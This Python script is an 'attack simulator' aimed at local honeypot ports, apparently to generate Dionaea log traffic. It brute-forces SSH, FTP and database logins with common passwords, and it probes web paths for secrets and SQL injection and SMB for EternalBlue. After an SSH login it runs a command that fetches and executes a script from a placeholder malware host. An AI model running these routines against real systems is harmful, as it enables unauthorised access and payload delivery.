import paramiko
import time
import random
import threading
import sys
import socket
import urllib.request
import urllib.error
from ftplib import FTP

# Configuration
TARGET_IP = "127.0.0.1"
PORTS = {
    "ssh": 2222,
    "ftp": 2121,
    "http": 8443,  # DionaeaHTTPS
    "smb": 4445,
    "mysql": 3307,
    "mssql": 14333
}

USERNAMES = ["root", "admin", "service", "user", "guest", "support", "sa"]
PASSWORDS = ["123456", "password", "admin123", "root", "toor", "qwerty", ""]

def print_status(protocol, message):
    colors = {
        "SSH": "\033[94m", # Blue
        "FTP": "\033[92m", # Green
        "WEB": "\033[93m", # Yellow
        "SMB": "\033[91m", # Red
        "SQL": "\033[95m", # Purple
        "END": "\033[0m"
    }
    color = colors.get(protocol, "")
    sys.stdout.write(f"\r{color}[{protocol}] {message}{colors['END']}\n")
    sys.stdout.flush()

def attack_ssh(): 
    user = random.choice(USERNAMES)
    pwd = random.choice(PASSWORDS)
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        print_status("SSH", f"Brute-forcing {user}@{TARGET_IP}:{PORTS['ssh']}...")
        client.connect(TARGET_IP, port=PORTS['ssh'], username=user, password=pwd, timeout=3)
        client.exec_command("wget http://malware-dist.com/payload.sh -O /tmp/payload.sh; chmod +x /tmp/payload.sh; /tmp/payload.sh")
        time.sleep(1)
        client.close()
    except Exception:
        pass

def attack_ftp():
    user = random.choice(["anonymous", "admin", "root"])
    pwd = random.choice(["anonymous@test.com", "admin", "123456"])
    try:
        print_status("FTP", f"Attempting login as {user} on port {PORTS['ftp']}...")
        ftp = FTP()
        ftp.connect(TARGET_IP, PORTS['ftp'], timeout=3)
        ftp.login(user=user, passwd=pwd)
        ftp.cwd("/")
        ftp.quit()
    except Exception:
        pass

def attack_web():
    payloads = [
        "/.env", "/admin/", "/wp-login.php", "/config.php",
        "/?id=1' OR 1=1--", "/cgi-bin/test.cgi", "/upload.php"
    ]
    path = random.choice(payloads)
    
    try:
        print_status("WEB", f"Scanning for vulnerabilities at {TARGET_IP}:{PORTS['http']}{path}...")
        # Note: Dionaea port 8443 is HTTP/HTTPS. We send a basic HTTP GET to trigger the honeypot log.
        req = urllib.request.Request(f"http://{TARGET_IP}:{PORTS['http']}{path}", headers={'User-Agent': 'Mozilla/5.0 (Nmap/7.92)'})
        urllib.request.urlopen(req, timeout=3)
    except Exception:
        # Expected to fail since it's a honeypot, but the connection hits the log!
        pass

def attack_sql():
    port = random.choice([PORTS['mysql'], PORTS['mssql']])
    db_type = "MySQL" if port == PORTS['mysql'] else "MSSQL"
    user = "root" if db_type == "MySQL" else "sa"
    print_status("SQL", f"Brute-forcing {db_type} on port {port} as {user}...")
    try:
        s = socket.socket()
        s.settimeout(3)
        s.connect((TARGET_IP, port))
        # Send garbage or basic handshake packet to trigger honeypot log
        s.send(b"\x00\x00\x00\x00") 
        time.sleep(0.5)
        s.close()
    except Exception:
        pass

def attack_smb():
    print_status("SMB", f"Probing for EternalBlue/WannaCry vulnerability on port {PORTS['smb']}...")
    try:
        s = socket.socket()
        s.settimeout(3)
        s.connect((TARGET_IP, PORTS['smb']))
        # Send raw SMB negotiate protocol request
        smb_negotiate = b"\x00\x00\x00\x54\xff\x53\x4d\x42\x72\x00\x00\x00\x00\x18\x01\x28\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x55\x12\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
        s.send(smb_negotiate)
        time.sleep(0.5)
        s.close()
    except Exception:
        pass

def start_simulation(intensity_delay=1.0):
    print("\n=======================================================")
    print("💀 ADVANCED MULTI-PROTOCOL ATTACK SIMULATOR 💀")
    print("Vectors Active: SSH, FTP, HTTP, MySQL, MSSQL, SMB")
    print("=======================================================\n")
    
    attack_functions = [attack_ssh, attack_ftp, attack_web, attack_sql, attack_smb]
    
    while True:
        attack = random.choice(attack_functions)
        t = threading.Thread(target=attack)
        t.start()
        time.sleep(intensity_delay)

if __name__ == "__main__":
    delay = 1.0
    if len(sys.argv) > 1 and sys.argv[1] == "--intensity":
        if len(sys.argv) > 2 and sys.argv[2] == "high":
            delay = 0.8
    
    try:
        start_simulation(delay)
    except KeyboardInterrupt:
        print("\n\n[!] Simulation aborted by user.")

